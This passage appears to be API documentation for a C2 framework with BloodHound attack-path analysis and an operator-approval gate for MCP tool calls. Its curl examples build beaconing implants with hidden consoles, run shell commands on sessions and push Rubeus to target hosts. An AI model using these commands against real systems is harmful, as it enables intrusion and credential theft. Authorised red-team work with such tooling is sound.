`AdminTo`, `CanRDP`, `CanPSRemote`, `ExecuteDCOM`, `DCSync` and ACL edges in both
directions. Relationship lists in the detail are capped at 1500 per direction
(`truncated: true` when totals exceed that); use the relationships route for paging.
Edge explanations cover the SharpHound/BloodHound relationship set including
`AddAllowedToAct`, `ClaimSpecialIdentity`, `RemoteInteractiveLogonRight`, etc.

### `GET /api/hound/objects/{id}/relationships?direction=both&rel=&limit=200&offset=0`

`direction` is `in`, `out` or `both` (default `both`; response echoes `all` for both);
400 for anything else. `rel` filters to one relation (`MemberOf`, `HasSession`,
`AdminTo`, `GenericAll`, `DCSync`, …). `limit` 1–1000.

```json
{ "id": "S-1-5-21-...-1104", "direction": "all", "rel": "", "total": 9, "limit": 2, "offset": 0,
  "edges": [ { "src": "...", "dst": "...", "rel": "GenericAll", "category": "acl",
               "props": { "isacl": true }, "direction": "in", "other": { "...": "node summary" },
               "explanation": "full control over the target object" } ] }
```

### `POST /api/hound/path`

Body: `{"source":"ADMIN@TESTLAB.LOCAL","target":"DOMAIN ADMINS@TESTLAB.LOCAL","max_depth":6,"limit":5}`.
`source` is required (400 otherwise); `target` may be omitted/empty to analyse paths
to the nearest high-value / tier-zero objects (up to 6 candidates, at most 2 per
kind, max 3 paths each). `max_depth` 1–12 (default 6), `limit` 1–12 (default 5).
Pathfinding runs in the C2 (`hound_analysis`, BFS over the stored graph edges); 400 when the graph is empty; 404 when source/target is unknown or ambiguous.

```json
{ "source": { "...": "node summary" }, "target": { "...": "node summary" }, "to_highvalue": false,
  "max_depth": 6, "count": 1,
  "paths": [ { "hops": 1, "score": 10, "target_id": "S-1-5-21-...-512",
               "target_name": "DOMAIN ADMINS@TESTLAB.LOCAL", "target_kind": "Group",
               "node_ids": ["...-2116", "...-512"],
               "nodes": [ { "...": "node summary" } ],
               "edges": [ { "src": "...-2116", "dst": "...-512", "rel": "MemberOf",
                            "category": "membership", "props": { "isacl": false },
                            "from": { "...": "node summary" }, "to": { "...": "node summary" },
                            "explanation": "member of the group" } ],
               "narrative": "ADMIN -[MemberOf]-> DOMAIN ADMINS: member of the group" } ] }
```

`message` is present when `count` is 0. Every path/edge is explanatory only.

### `GET /api/hound/findings?severity=&kind=&subject_id=&limit=100&offset=0`

`severity` must be `critical`, `high`, `medium`, `low` or `info` (400 otherwise);
`kind` and `subject_id` filter; `limit` 1–500.

```json
{ "findings": [ { "id": "1909136a145bee12d0b12428", "kind": "dcsync_rights", "title": "...",
                  "severity": "critical", "subject_id": "S-1-5-21-...-1106",
                  "subject_name": "ALICE ADMINS", "subject_kind": "User", "summary": "...",
                  "explanation": "...", "evidence": { "edge": "DCSync", "derived_from": "GetChanges+GetChangesAll" },
                  "created_at": 1797821941000 } ],
  "total": 22, "limit": 100, "offset": 0,
  "counts_by_severity": { "critical": 3, "high": 11, "medium": 8 } }
```

Finding kinds, all computed in the C2 (`compute_findings`) from the stored graph
on every read: `kerberoastable_user`, `asrep_roastable_user`,
`unconstrained_delegation`, `dcsync_rights`, `sid_history`,
`admin_path_to_highvalue`. Explanatory only - nothing is executed.

### `GET /api/hound/stats`

`{objects, edges, findings, objects_by_kind, edges_by_category,
top_relationships:[{rel,count}], findings_by_severity, domains:[node summary],
last_import, last_updated, last_updated_time, import_count, data_source}` - all
graph numbers are computed from the local SharpHound store (`data_source` is
`"SharpHound (local)"`).

### `GET /api/hound/clients?status=&q=&limit=500&offset=0`

Live HOUND Client status for every AD Computer in the BloodHound snapshot.
`status` must be `ACTIVE`, `OFFLINE`, `NOT REGISTERED` or `UNKNOWN` (400 otherwise);
`q` filters on name, display name, SAM, host key, id or description; `limit` 1–5000.

```json
{ "clients": [ { "...": "object fields", "client_status": "ACTIVE",
                 "client": { "status": "ACTIVE", "registered": true, "online": true,
                             "host_key": "ws01", "reason": "...", "last_seen": 0,
                             "last_seen_time": "...", "session": { "...": "session summary" } } } ],
  "total": 1,
  "counts": { "ACTIVE": 1, "OFFLINE": 0, "NOT REGISTERED": 4, "UNKNOWN": 0 },
  "unmatched_sessions": [ { "...": "session summary", "status": "UNMATCHED" } ],
  "unmatched_count": 0,
  "generated_at": 1797816895674, "generated_time": "2026-12-21T01:34:55Z",
  "heartbeat_window_ms": 12000 }
```

The registry is computed only from live C2 sessions and joined to BloodHound
Computer facts at read time. Matching is by normalised hostname/host_key (never by
creating a second graph node, never by writing status into BloodHound). No session
with that host key → `NOT REGISTERED`; an online session (`last_seen` within 12 s)
→ `ACTIVE`; only stale sessions → `OFFLINE`; no usable host key → `UNKNOWN`.
Sessions whose hostname matches no AD computer are listed in `unmatched_sessions`.
Live fixture: 5 BloodHound computers → `NOT REGISTERED` 4, `UNKNOWN` 1 (a
placeholder computer with no host key).

### `GET /api/hound/audit?limit=100&tool=&decision=`

MCP audit trail (C2-local `hg_audit`), newest first (`limit` 1–500). `decision`
filters exactly: `allowed`, `pending_approval`, `approval_pending`, `approved`,
`rejected`, `denied`, `policy_updated`. Works even while BloodHound is down.

```json
{ "count": 3, "limit": 3, "entries": [ { "id": 45, "ts": 1797816619196, "time": "2026-12-21T01:30:19Z",
    "actor": "mcp", "tool": "graph_path_analysis", "args": { "source": "jdoe", "max_depth": 4 },
    "args_hash": "7c47...2a3a", "decision": "denied", "reason": "approval already consumed",
    "approval_id": "apr_e5618b0277a7b69a" } ] }
```

`actor` is `mcp` for API-key calls and the operator username for JWT calls.

### `GET /api/hound/approvals?status=&limit=50`

`status` may be `pending`, `approved`, `denied`, `expired` or `consumed` (otherwise
400); `limit` 1–200. Response `{approvals:[...], count, status}`; each approval:
`{id, tool, args, args_hash, status, requested_at, requested_time, expires_at,
expires_time, decided_at, decided_by, reason, consumed_at}`. Pending approvals expire
after 10 minutes (`expires_at`); expiry is applied lazily whenever approvals or
authorize are touched.

### `POST /api/hound/approvals/{id}/decide`

Operator JWT only. Body `{"approve": true|false, "reason": "optional text"}`.
`approve` must be a boolean (400 otherwise). 404 unknown approval; 409 when the
approval is not `pending` (already approved/denied/expired/consumed). Writes an audit
entry (`approved` or `rejected`, actor = operator) and returns `{approval}`. An
approved approval can be consumed exactly once by the MCP authorize call it was
created for. `X-API-Key` alone gets `401 {"error":"operator login required"}`.

### `GET /api/hound/mcp/policy`

`{ "policy": [ { "tool": "graph_path_analysis", "title": "Graph Path Analysis",
"description": "...", "enabled": true, "approval_required": true, "updated_at": 0 } ],
"tools": 8 }`. Default policy seeds all 8 tools enabled; `approval_required` is `true`
for `graph_path_analysis` and `get_security_findings` and `false` for the other six.

### `PATCH /api/hound/mcp/policy/{tool}`

Operator JWT only. Body must contain at least one boolean: `enabled` and/or
`approval_required` (400 when neither is given; 404 unknown tool). Writes a
`policy_updated` audit entry whose args are the changed fields and returns
`{policy}`.

### `POST /api/hound/mcp/authorize`

Called by the MCP bridge before every HOUND tool runs. Body:
`{"tool":"graph_path_analysis","args":{"source":"jdoe"},"approval_id":"apr_..."}`
(`approval_id` optional). `approval_id` is removed before `args` is canonicalised
and hashed (`args_hash`), so an approval is bound to the exact tool and arguments.
C2-local: it answers even while BloodHound is down (the subsequent tool call then
fails with the 502 above).

| Response (`200` unless noted) | When |
|---|---|
| `{"decision":"allow","tool":...,"args_hash":...,"approval_required":false}` | Policy allows without approval. Audit `allowed` |
| `{"decision":"approval_required","status":"pending","approval_id":"apr_...","tool":...,"args_hash":...,"reused":false,"requested_at":...,"expires_at":...,"expires_time":...,"message":"..."}` | Policy requires approval and no `approval_id` was supplied. An identical pending request is returned again with the same id and `"reused":true`. Audit `pending_approval` |
| `{"decision":"approval_pending","status":"pending","approval_id":"apr_...","tool":...,"expires_at":...,"expires_time":...,"message":"..."}` | `approval_id` refers to a request the operator has not decided yet. Audit `approval_pending` |
| `{"decision":"allow","tool":...,"args_hash":...,"approval_id":"apr_...","approval_required":true}` | `approval_id` refers to an approved request for the same tool + args; it is consumed now. Audit `allowed` with the approval id |
| `403 {"decision":"denied","status":"...","tool":...,"args_hash":...,"reason":"..."}` | `status` is one of `invalid` (empty tool), `unknown_tool`, `disabled` (tool policy disabled), `invalid_approval`, `mismatch` (tool/args differ from the approval), `denied` (operator rejected), `consumed` (already used), `expired`. Audit `denied` |

Only `approval_required` and `approval_pending` are non-terminal: repeat the identical
call with the returned `approval_id` after the operator decides.

---

## curl examples

```bash
TOKEN=$(curl -s localhost:8080/api/auth/login -H 'content-type: application/json' \
  -d '{"username":"admin","password":"..."}' | jq -r .token)

# sessions
curl -s localhost:8080/api/sessions -H "authorization: Bearer $TOKEN" | jq

# shell on a session
curl -s -X POST localhost:8080/api/sessions/$SID/tasks \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"type":"shell","args":{"cmd":"whoami /priv"}}' | jq

# one TLS listener for both HTTPS and WSS
curl -s -X POST localhost:8080/api/listeners \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"name":"tls-8443","kind":"tls","bind_port":8443,
       "callback_host":"203.0.113.10"}' | jq

# build an artifact with all three transports
curl -s -X POST localhost:8080/api/payloads \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"name":"strikehound","endpoints":[
        {"kind":"https","host":"203.0.113.10","port":8443},
        {"kind":"wss","host":"203.0.113.10","port":8443},
        {"kind":"tcp","host":"203.0.113.10","port":4445}],
      "sleep":10,"jitter":20}' | jq

# hidden console, password-protected channel — artifact is clean, no tools inside
curl -s -X POST localhost:8080/api/payloads \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"name":"ad-ops","endpoints":[{"kind":"https","host":"203.0.113.10","port":8443}],
      "sleep":15,"jitter":30,"hidden_console":true,
      "password":"correct horse battery staple"}' | jq '.payload | {id,tag,hidden_console,password_protected}'

# after it checks in: push a catalog tool to the target at a chosen path
curl -s -X POST localhost:8080/api/sessions/$SID/push-tool \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"tool":"rubeus","path":"C:\\Windows\\Temp\\"}' | jq '.push | {path,size,chunks,last_task}'
curl -s localhost:8080/api/tasks/$LAST_TASK -H "authorization: Bearer $TOKEN" | jq '.task | {status,result,error}'

# recover-check the build password at any time
curl -s -X POST localhost:8080/api/payloads/$PID/verify \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -d '{"password":"correct horse battery staple"}' | jq

# HOUND GRAPH: upload a SharpHound zip; parsed locally into c2.db (raw body, 256 MB limit)
curl -s -X POST "localhost:8080/api/hound/imports?filename=20261221.zip" \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/zip' \
  --data-binary @20261221.zip | jq '.import | {status,files_ok,files_total,objects_count,edges_count}'
curl -s "localhost:8080/api/hound/imports?limit=5" -H "authorization: Bearer $TOKEN" \
  | jq '.imports[] | {filename,status,files_ok,files_total,error}'
# or JSON wrapper: {"filename":"20261221.zip","content_base64":"UEsDB..."}
# response status is "done" or "error"; no polling needed

# search, detail, path analysis, live client status, findings
curl -s "localhost:8080/api/hound/objects?q=jdoe" -H "authorization: Bearer $TOKEN" | jq
curl -s "localhost:8080/api/hound/objects/jdoe" -H "authorization: Bearer $TOKEN" | jq '{object, client_status, findings}'
curl -s -X POST localhost:8080/api/hound/path -H "authorization: Bearer $TOKEN" \
  -H 'content-type: application/json' -d '{"source":"jdoe","max_depth":6,"limit":5}' | jq '.paths[] | {hops,target_name,narrative}'
curl -s "localhost:8080/api/hound/clients?status=ACTIVE" -H "x-api-key: $MCP_API_KEY" | jq '{counts,unmatched_count}'
curl -s "localhost:8080/api/hound/findings?severity=critical" -H "authorization: Bearer $TOKEN" | jq '.findings[] | {severity,kind,subject_name}'

# MCP approval flow: authorize with the API key, approve with the operator JWT, repeat with approval_id
curl -s -X POST localhost:8080/api/hound/mcp/authorize -H "x-api-key: $MCP_API_KEY" \
  -H 'content-type: application/json' -d '{"tool":"graph_path_analysis","args":{"source":"jdoe"}}' | jq
# -> {"decision":"approval_required","approval_id":"apr_...",...}
curl -s -X POST localhost:8080/api/hound/approvals/apr_.../decide \
  -H "authorization: Bearer $TOKEN" -H 'content-type: application/json' -d '{"approve":true}' | jq
curl -s -X POST localhost:8080/api/hound/mcp/authorize -H "x-api-key: $MCP_API_KEY" \
  -H 'content-type: application/json' \
  -d '{"tool":"graph_path_analysis","args":{"source":"jdoe"},"approval_id":"apr_..."}' | jq
```

MCP clients authenticate with the API key instead of a JWT:

```bash
curl -s localhost:8080/api/sessions -H "x-api-key: $MCP_API_KEY" | jq
```
